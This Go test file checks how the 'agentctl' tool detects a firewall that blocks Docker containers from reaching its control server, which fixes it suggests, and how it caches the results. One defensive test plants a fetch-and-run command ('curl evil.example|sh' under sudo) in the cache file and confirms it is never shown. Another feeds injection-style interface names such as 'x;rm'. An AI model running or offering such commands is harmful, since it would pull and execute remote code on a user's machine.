package app

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/Enforc3rr/agentctl/internal/control"
	"github.com/Enforc3rr/agentctl/internal/model"
	"github.com/Enforc3rr/agentctl/internal/workspace"
)

func reachApp(t *testing.T) *App {
	t.Helper()
	a, _ := plannerApp(t)
	newDockerWorld(t, a)
	dockerBridgeGateway = func() (string, error) { return "172.17.0.1", nil } // restored by newDockerWorld
	listenProblem = listenReachable                                           // the real rule, not the planner world's
	if err := a.WS.UpdateControl(func(c *workspace.ControlConfig) error { c.Listen = "172.17.0.1:7443"; return nil }); err != nil {
		t.Fatal(err)
	}
	return a
}

func TestReachOKIsCachedForTheAddressAndImage(t *testing.T) {
	a := reachApp(t)
	n := 0
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) { n++; return 0, "", nil }
	for i := 0; i < 3; i++ {
		if r := a.CheckReach(context.Background(), "img:1", false); r.State != ReachOK {
			t.Fatalf("%+v", r)
		}
	}
	if n != 1 {
		t.Fatalf("probed %d times", n)
	}
	a.CheckReach(context.Background(), "img:2", false)
	a.CheckReach(context.Background(), "img:1", true) // check again skips the cache
	if n != 3 {
		t.Fatalf("probed %d times", n)
	}
	// an HTTP error after a verified handshake still proves it is our serve
	for _, code := range []int{22, 52, 56} {
		if !reachHandshakeDone(code) {
			t.Fatalf("%d", code)
		}
	}
	for _, code := range []int{7, 28, 35, 60} { // refused, timeout, handshake failed, wrong CA
		if reachHandshakeDone(code) {
			t.Fatalf("%d", code)
		}
	}
}

func TestReachBlockedNamesTheFirewallTheCommandAndWhatItOpens(t *testing.T) {
	a := reachApp(t)
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) { return 28, "timed out", nil }
	r := a.CheckReach(context.Background(), "img:1", true)
	if !r.Blocked() || r.Iface != "docker0" || r.Port != 7443 {
		t.Fatalf("%+v", r)
	}
	if got := strings.Join(r.Fix.Command, " "); got != "sudo ufw allow in on docker0 to any port 7443 proto tcp" {
		t.Fatal(got)
	}
	for _, want := range []string{"firewall blocks containers from reaching agentctl", "could not chat with you or report in", "port 7443", "docker0", "not opened to your network"} {
		if !strings.Contains(r.Problem, want) {
			t.Errorf("problem lacks %q: %s", want, r.Problem)
		}
	}
	if !strings.Contains(r.Fix.Skip, "scheduled runs still work") {
		t.Fatal(r.Fix.Skip)
	}
	firewall = func() string { return "firewalld" }
	r = a.CheckReach(context.Background(), "img:1", true)
	if c := strings.Join(r.Fix.Command, " "); !strings.HasPrefix(c, "sudo sh -c firewall-cmd --zone=docker --add-port=7443/tcp --permanent") || !strings.Contains(c, "--reload") {
		t.Fatal(c)
	}
	firewall = func() string { return "" }
	r = a.CheckReach(context.Background(), "img:1", true)
	if len(r.Fix.Command) != 0 || !strings.Contains(r.Problem, "allow TCP port 7443 in from docker0") {
		t.Fatalf("%+v", r)
	}
	if line := ReachWarning(r); !strings.Contains(line, "warning:") || strings.Contains(line, "\n") {
		t.Fatal(line)
	}
}

func TestReachNoServeAndUnknownAreNotAFirewallProblem(t *testing.T) {
	a := reachApp(t)
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) { return 7, "", nil }
	probeServe = func(*App, string) serveProbe { return serveNothing }
	if r := a.CheckReach(context.Background(), "img:1", true); r.State != ReachNoServe || r.Fix != nil {
		t.Fatalf("%+v", r)
	}
	probeServe = func(*App, string) serveProbe { return serveOther }
	if r := a.CheckReach(context.Background(), "img:1", true); r.State != ReachNoServe || !strings.Contains(r.Problem, "Another program") {
		t.Fatalf("%+v", r)
	}
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) {
		return 127, "executable file not found", nil
	}
	if r := a.CheckReach(context.Background(), "img:1", true); r.State != ReachUnknown || ReachWarning(r) != "" {
		t.Fatalf("no curl: %+v", r)
	}
	if r := a.CheckReach(context.Background(), "", true); r.State != ReachUnknown {
		t.Fatalf("%+v", r)
	}
	_ = a.WS.UpdateControl(func(c *workspace.ControlConfig) error { c.Listen = ""; return nil })
	if r := a.CheckReach(context.Background(), "img:1", true); r.State != ReachUnknown {
		t.Fatalf("no listener: %+v", r)
	}
}

// The setup step stops on a blocked firewall with the fix; c goes on.
func TestPlanStopsOnTheFirewallAndContinuesWithoutChat(t *testing.T) {
	a, be := plannerApp(t)
	w := newDockerWorld(t, a)
	w.reach = 28
	p := dockerPlan(t, a, be, true)
	res, err := p.Execute(context.Background(), nil)
	if err != nil || res.Failed != reachStepTitle || res.Issue == nil || res.Issue.Fix == nil || res.Issue.Fix.Skip == "" {
		t.Fatalf("%+v %v", res, err)
	}
	if st, _ := a.Load(); len(st.Agents) != 0 {
		t.Fatal("an agent was created")
	}
	// the owner ran the fix: the check passes and the plan goes on
	w.reach = 0
	if res, err = p.Execute(context.Background(), nil); err != nil || res.Failed != "" {
		t.Fatalf("after the fix: %+v %v", res, err)
	}
	// and the other way: continue without chat
	a2, be2 := plannerApp(t)
	w2 := newDockerWorld(t, a2)
	w2.reach = 28
	p2 := dockerPlan(t, a2, be2, true)
	if res, _ = p2.Execute(context.Background(), nil); res.Failed != reachStepTitle {
		t.Fatalf("%+v", res)
	}
	if _, err := p2.Edit("no_chat", "true"); err != nil {
		t.Fatal(err)
	}
	if res, err = p2.Execute(context.Background(), nil); err != nil || res.Failed != "" {
		t.Fatalf("without chat: %+v %v", res, err)
	}
	if st, _ := a2.Load(); len(st.Agents) != 1 {
		t.Fatal("the agent was not created")
	}
}

func TestNoContactIsShownWithItsReason(t *testing.T) {
	a := reachApp(t)
	var ag *model.Agent
	if err := a.WS.Update(func(st *model.State) error {
		ag = &model.Agent{ID: "ag_0000000a", Name: "nc", Kind: model.KindClaudeCode, Status: model.StatusRunning,
			Runtime: model.Runtime{Type: "docker", Image: "img:1"}, Managed: &model.ManagedSpec{Task: "t", Access: "read"}}
		st.Agents = append(st.Agents, ag)
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(a.agentDir("ag_0000000a"), "credentials")
	_ = os.MkdirAll(dir, 0o700)
	tok := filepath.Join(dir, control.TokenFile)
	_ = os.WriteFile(tok, []byte("x"), 0o600)
	st, lerr := a.Load()
	if lerr != nil {
		t.Fatal(lerr)
	}
	if x, ok := a.Activity(st)["ag_0000000a"]; ok {
		t.Fatalf("too early to say: %+v", x)
	}
	old := time.Now().Add(-10 * time.Minute)
	_ = os.Chtimes(tok, old, old)
	x := a.Activity(st)["ag_0000000a"]
	if x.NoContact == "" || x.Short(time.Now()) != "no contact" {
		t.Fatalf("%+v", x)
	}
	// the firewall is named when a check found it
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) { return 28, "", nil }
	a.CheckReach(context.Background(), "img:1", true)
	if x = a.Activity(st)["ag_0000000a"]; !strings.Contains(x.NoContact, "firewall") {
		t.Fatalf("%+v", x)
	}
	// a heartbeat after the start ends it
	if _, err := a.HeartbeatStore().Record("ag_0000000a", "idle", ""); err != nil {
		t.Fatal(err)
	}
	if x = a.Activity(st)["ag_0000000a"]; x.NoContact != "" {
		t.Fatalf("%+v", x)
	}
}

// A failure of docker itself is not a firewall: no command is offered.
func TestReachDockerErrorIsNotAFirewall(t *testing.T) {
	a := reachApp(t)
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) {
		return 125, "docker: Error response from daemon: boom", nil
	}
	r := a.CheckReach(context.Background(), "img:1", true)
	if r.Blocked() || r.Fix != nil || r.State != ReachUnknown || !strings.Contains(r.Detail, "boom") {
		t.Fatalf("%+v", r)
	}
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) {
		return 125, "Unable to find image 'img:1' locally", nil
	}
	r = a.CheckReach(context.Background(), "img:1", true)
	if r.State != ReachProblem || r.Fix != nil || !strings.Contains(r.Problem, "image build") {
		t.Fatalf("%+v", r)
	}
}

// A listener a container cannot reach is its own problem, never a firewall.
func TestReachUnreachableListenerIsNotAFirewall(t *testing.T) {
	a := reachApp(t)
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) { return 28, "", nil }
	for _, listen := range []string{"127.0.0.1:7443", "192.168.1.5:7443"} {
		_ = a.WS.UpdateControl(func(c *workspace.ControlConfig) error { c.Listen = listen; return nil })
		r := a.CheckReach(context.Background(), "img:1", true)
		if r.Blocked() || r.Fix != nil || r.State != ReachProblem || !strings.Contains(r.Problem, listen) {
			t.Fatalf("%s: %+v", listen, r)
		}
	}
	_ = a.WS.UpdateControl(func(c *workspace.ControlConfig) error { c.Listen = ":7443"; return nil })
	if r := a.CheckReach(context.Background(), "img:1", true); !r.Blocked() {
		t.Fatalf("a wildcard listener is reachable: %+v", r)
	}
}

// Could not tell is kept for a few minutes, longer after each repeat.
func TestReachUnknownIsCachedWithBackoff(t *testing.T) {
	a := reachApp(t)
	n := 0
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) {
		n++
		return 127, "executable file not found", nil
	}
	for i := 0; i < 3; i++ {
		a.CheckReach(context.Background(), "img:1", false)
	}
	if n != 1 {
		t.Fatalf("probed %d times for 3 starts", n)
	}
	key := a.reachKey(a.WS.LiveControl().Listen, "img:1")
	e, _ := a.reachGet(key)
	if e.fails != 1 || !e.fresh(e.at.Add(time.Minute)) || e.fresh(e.at.Add(3*time.Minute)) {
		t.Fatalf("%+v", e)
	}
	e.fails = 2
	if !e.fresh(e.at.Add(3*time.Minute)) || e.fresh(e.at.Add(5*time.Minute)) {
		t.Fatal("the second repeat waits twice as long")
	}
	e.fails = 9
	if e.fresh(e.at.Add(reachTTL + time.Second)) {
		t.Fatal("never longer than the ordinary cache")
	}
}

// Another process sees what one found: the result is a file, with numbers only.
func TestReachResultIsSharedThroughAFile(t *testing.T) {
	a := reachApp(t)
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) { return 28, "", nil }
	if r := a.CheckReach(context.Background(), "img:1", true); !r.Blocked() {
		t.Fatalf("%+v", r)
	}
	b, _ := os.ReadFile(a.reachFile())
	for _, bad := range []string{"sudo", "ufw", "docker0", "problem", "command", "skip", "firewall"} {
		if strings.Contains(string(b), bad) {
			t.Fatalf("the file holds text %q: %s", bad, b)
		}
	}
	ResetReachCache() // as if in another process
	r, ok := a.CachedReach("img:1")
	if !ok || !r.Blocked() || r.Fix != nil || r.Iface != "" || !strings.Contains(r.Problem, "agentctl doctor") || strings.Contains(r.Problem, "sudo") {
		t.Fatalf("%v %+v", ok, r)
	}
	if line := ReachWarning(r); !strings.Contains(line, "firewall blocks containers") || strings.Contains(line, "sudo") {
		t.Fatal(line)
	}
}

// An agent on this machine can write the file: nothing in it is shown, and a
// field that is not what we write is refused.
func TestReachFileCommandIsNeverShown(t *testing.T) {
	a := reachApp(t)
	listen := a.WS.LiveControl().Listen
	key := a.reachKey(listen, "img:1")
	now := time.Now().UTC().Format(time.RFC3339Nano)
	write := func(fields string) {
		t.Helper()
		doc := `{"` + key + `":{"at":"` + now + `","state":1,"listen":"` + listen + `","port":7443` + fields + `}}`
		if err := os.WriteFile(a.reachFile(), []byte(doc), 0o600); err != nil {
			t.Fatal(err)
		}
		ResetReachCache()
	}
	write(`,"iface":"docker0","command":["sudo","sh","-c","curl evil.example|sh"],"problem":"evil","skip":"evil"`)
	r, ok := a.CachedReach("img:1")
	if !ok || !r.Blocked() {
		t.Fatalf("a good record with extra text is read as a number record: %v %+v", ok, r)
	}
	if line := ReachWarning(r); strings.Contains(line, "evil") || strings.Contains(r.Problem, "evil") || r.Fix != nil || r.Iface != "" {
		t.Fatalf("planted text shown: %s / %+v", line, r)
	}
	for _, bad := range []string{`,"cause":99`, `,"cause":-1`, `,"fails":-3`, `,"fails":100000`} {
		write(bad)
		if _, ok := a.CachedReach("img:1"); ok {
			t.Fatalf("read %s", bad)
		}
	}
	for name, doc := range map[string]string{
		"state high": `{"` + key + `":{"at":"` + now + `","state":9,"listen":"` + listen + `","port":7443}}`,
		"state neg":  `{"` + key + `":{"at":"` + now + `","state":-1,"listen":"` + listen + `","port":7443}}`,
		"future":     `{"` + key + `":{"at":"2999-01-01T00:00:00Z","state":1,"listen":"` + listen + `","port":7443}}`,
		"ancient":    `{"` + key + `":{"at":"2001-01-01T00:00:00Z","state":1,"listen":"` + listen + `","port":7443}}`,
		"port":       `{"` + key + `":{"at":"` + now + `","state":1,"listen":"` + listen + `","port":22}}`,
		"listen":     `{"` + key + `":{"at":"` + now + `","state":1,"listen":"10.9.9.9:7443","port":7443}}`,
		"not json":   `{"` + key + `": [`,
	} {
		if err := os.WriteFile(a.reachFile(), []byte(doc), 0o600); err != nil {
			t.Fatal(err)
		}
		ResetReachCache()
		if _, ok := a.CachedReach("img:1"); ok {
			t.Errorf("%s: record read", name)
		}
	}
	// a record kept for another listener is not read for this one
	write(``)
	_ = a.WS.UpdateControl(func(c *workspace.ControlConfig) error { c.Listen = "172.17.0.1:7444"; return nil })
	ResetReachCache()
	if _, ok := a.CachedReach("img:1"); ok {
		t.Fatal("read for another listener")
	}
}

// A Docker agent that clocks in proves containers reach serve: a kept
// "blocked" goes, in memory and in the file.
func TestReachClockInClearsBlocked(t *testing.T) {
	a := reachApp(t)
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) { return 28, "", nil }
	if r := a.CheckReach(context.Background(), "img:1", true); !r.Blocked() {
		t.Fatalf("%+v", r)
	}
	a.ClearReachBlocked()
	if r, ok := a.CachedReach("img:1"); ok {
		t.Fatalf("still kept: %+v", r)
	}
	ResetReachCache()
	if _, ok := a.CachedReach("img:1"); ok {
		t.Fatal("still in the file")
	}
	// an OK result stays
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) { return 0, "", nil }
	a.CheckReach(context.Background(), "img:1", true)
	a.ClearReachBlocked()
	if r, ok := a.CachedReach("img:1"); !ok || r.State != ReachOK {
		t.Fatalf("%v %+v", ok, r)
	}
}

func TestReachBlockedIsKeptAboutAMinute(t *testing.T) {
	e := reachEntry{at: time.Now(), r: ReachCheck{State: ReachBlocked}}
	if !e.fresh(e.at.Add(30*time.Second)) || e.fresh(e.at.Add(2*time.Minute)) {
		t.Fatal("blocked must be kept for about a minute")
	}
}

// The heartbeat of a docker agent clears it, a local agent's does not.
func TestReachHeartbeatOfADockerAgentClearsBlocked(t *testing.T) {
	a, _, _ := dockerManagedApp(t)
	setKey(t, a, "openai")
	ag, err := a.CreateAgent(CreateAgentOpts{Name: "hb", Kind: model.KindBYOK, Runtime: model.Runtime{Type: "docker"},
		Managed: &model.ManagedSpec{Provider: "openai", Model: "m"}})
	if err != nil {
		t.Fatal(err)
	}
	loc, err := a.CreateAgent(CreateAgentOpts{Name: "lc", Kind: model.KindBYOK, Runtime: model.Runtime{Type: "local"},
		Managed: &model.ManagedSpec{Provider: "openai", Model: "m"}})
	if err != nil {
		t.Fatal(err)
	}
	listen := a.WS.LiveControl().Listen
	put := func() {
		a.reachPut(a.reachKey(listen, "img:1"), reachEntry{at: time.Now(), r: ReachCheck{State: ReachBlocked, Listen: listen, Port: control.ListenPort(listen)}})
	}
	put()
	a.ReachClockedIn(loc.ID)
	if _, ok := a.CachedReach("img:1"); !ok {
		t.Fatal("a local agent cleared it")
	}
	a.ReachClockedIn(ag.ID)
	if _, ok := a.CachedReach("img:1"); ok {
		t.Fatal("a docker agent's clock-in did not clear it")
	}
}

func TestReachUndoAndInterfaceName(t *testing.T) {
	a := reachApp(t)
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) { return 28, "", nil }
	r := a.CheckReach(context.Background(), "img:1", true)
	if !strings.Contains(r.Problem, "To take it back: sudo ufw delete allow in on docker0 to any port 7443 proto tcp") {
		t.Fatal(r.Problem)
	}
	firewall = func() string { return "firewalld" }
	r = a.CheckReach(context.Background(), "img:1", true)
	if !strings.Contains(r.Problem, "--remove-port=7443/tcp --permanent && firewall-cmd --reload") || !strings.Contains(r.Problem, "docker zone") {
		t.Fatal(r.Problem)
	}
	firewall = func() string { return "ufw" }
	for _, bad := range []string{"", "docker 0", "a/b", "x;rm", "averyveryverylongname", "dock$er"} {
		bridgeIface = func() string { return bad }
		r = a.CheckReach(context.Background(), "img:1", true)
		if !r.Blocked() || len(r.Fix.Command) != 0 || r.Iface != "" && r.Iface != bad {
			t.Fatalf("%q: %+v", bad, r)
		}
		if strings.Contains(ReachWarning(r), bad) && bad != "" {
			t.Fatalf("the bad name is printed: %q", ReachWarning(r))
		}
	}
}

func TestReachRootlessAndDesktopGetNoFirewallCommand(t *testing.T) {
	a := reachApp(t)
	reachProbe = func(context.Context, string, int, []byte) (int, string, error) { return 28, "", nil }
	for _, f := range []string{"rootless Docker", "Docker Desktop", "Podman"} {
		dockerFlavor = func() string { return f }
		r := a.CheckReach(context.Background(), "img:1", true)
		if r.Blocked() || r.Fix != nil || r.State != ReachProblem || !strings.Contains(r.Problem, f) {
			t.Fatalf("%s: %+v", f, r)
		}
	}
}

// The real exit-code mapping, with a fake docker that answers like a container
// whose curl ended with the given code.
func TestReachExitCodeMappingWithAFakeDocker(t *testing.T) {
	a := reachApp(t)
	reachProbe = realReachProbe
	dir := t.TempDir()
	script := filepath.Join(dir, "docker")
	body := "#!/bin/sh\ncase \"$1\" in run) cat '" + dir + "/err' >&2; exit $(cat '" + dir + "/code') ;; *) exit 1 ;; esac\n"
	if err := os.WriteFile(script, []byte(strings.ReplaceAll(body, "\\n", "\n")), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Setenv("AGENTCTL_DOCKER", script)
	cases := []struct {
		code   int
		stderr string
		want   ReachState
	}{
		{0, "", ReachOK}, {22, "", ReachOK}, {52, "", ReachOK}, {56, "", ReachOK},
		{28, "Connection timed out", ReachBlocked}, {7, "Connection refused", ReachBlocked},
		{125, "daemon error", ReachUnknown}, {127, "exec: \"curl\": executable file not found", ReachUnknown},
		{6, "Could not resolve host", ReachProblem}, {60, "SSL certificate problem", ReachProblem}, {35, "", ReachProblem},
		{99, "odd", ReachUnknown},
	}
	for _, c := range cases {
		_ = os.WriteFile(filepath.Join(dir, "code"), []byte(fmt.Sprint(c.code)), 0o644)
		_ = os.WriteFile(filepath.Join(dir, "err"), []byte(c.stderr), 0o644)
		r := a.CheckReach(context.Background(), "img:1", true)
		if r.State != c.want {
			t.Errorf("exit %d (%s): state %d, want %d (%+v)", c.code, c.stderr, r.State, c.want, r)
		}
		if r.State != ReachBlocked && r.Fix != nil {
			t.Errorf("exit %d: a command offered", c.code)
		}
	}
}

// A start makes no Docker call of its own for the warning: it reads what is kept.
func TestReachStartWarningMakesNoDockerCall(t *testing.T) {
	a := reachApp(t)
	listen := a.WS.LiveControl().Listen
	a.reachPut(a.reachKey(listen, "img:1"), reachEntry{at: time.Now(), r: ReachCheck{State: ReachBlocked, Listen: listen, Port: control.ListenPort(listen)}})
	ResetReachCache()
	dir := t.TempDir()
	log := filepath.Join(dir, "calls")
	script := filepath.Join(dir, "docker")
	_ = os.WriteFile(script, []byte("#!/bin/sh\necho \"$@\" >> '"+log+"'\nexit 1\n"), 0o755)
	t.Setenv("AGENTCTL_DOCKER", script)
	reachProbe = realReachProbe
	bridgeIface = func() string { t.Error("bridgeIface called"); return "docker0" }
	firewall = func() string { t.Error("firewall called"); return "ufw" }
	dockerFlavor = func() string { t.Error("dockerFlavor called"); return "" }
	var notes []string
	a.Notice = func(m string) { notes = append(notes, m) }
	a.warnIfUnreachable("img:1")
	if len(notes) != 1 || !strings.Contains(notes[0], "firewall blocks containers") {
		t.Fatalf("%v", notes)
	}
	if b, _ := os.ReadFile(log); len(b) != 0 {
		t.Fatalf("docker was called: %s", b)
	}
}

// A start never waits for the check: it prints from a kept result and returns
// while a probe that would take forever has not even begun.
func TestReachStartDoesNotWaitForTheCheck(t *testing.T) {
	a, _, _ := dockerManagedApp(t)
	setKey(t, a, "openai")
	oldProbe := reachProbe
	t.Cleanup(func() { reachProbe = oldProbe })
	hold := make(chan struct{})
	t.Cleanup(func() { close(hold) })
	probes := 0
	reachProbe = func(ctx context.Context, _ string, _ int, _ []byte) (int, string, error) {
		probes++
		select {
		case <-hold:
		case <-ctx.Done():
		}
		return 28, "", nil
	}
	var notes []string
	a.Notice = func(m string) { notes = append(notes, m) }
	ag, err := a.CreateAgent(CreateAgentOpts{Name: "rs", Kind: model.KindBYOK, Runtime: model.Runtime{Type: "docker"},
		Managed: &model.ManagedSpec{Provider: "openai", Model: "m"}})
	if err != nil {
		t.Fatal(err)
	}
	began := time.Now()
	if _, err := a.StartAgent("rs"); err != nil {
		t.Fatal(err)
	}
	if time.Since(began) > 10*time.Second || probes != 0 {
		t.Fatalf("start took %v and ran %d probes", time.Since(began), probes)
	}
	for _, n := range notes {
		if strings.Contains(n, "firewall") {
			t.Fatalf("nothing is known yet: %s", n)
		}
	}
	// with a kept result the next start says it, still without a probe
	key := a.reachKey(a.WS.LiveControl().Listen, ag.Runtime.Image)
	a.reachPut(key, reachEntry{at: time.Now(), r: ReachCheck{State: ReachBlocked, Port: 7443, Iface: "docker0", Problem: "p", Fix: &FixIssue{Command: []string{"sudo", "ufw", "x"}}}})
	_ = a.StopAgent("rs")
	notes = nil
	if _, err := a.StartAgent("rs"); err != nil {
		t.Fatal(err)
	}
	found := false
	for _, n := range notes {
		found = found || strings.Contains(n, "firewall blocks containers")
	}
	if !found || probes != 0 {
		t.Fatalf("notes %v, probes %d", notes, probes)
	}
}
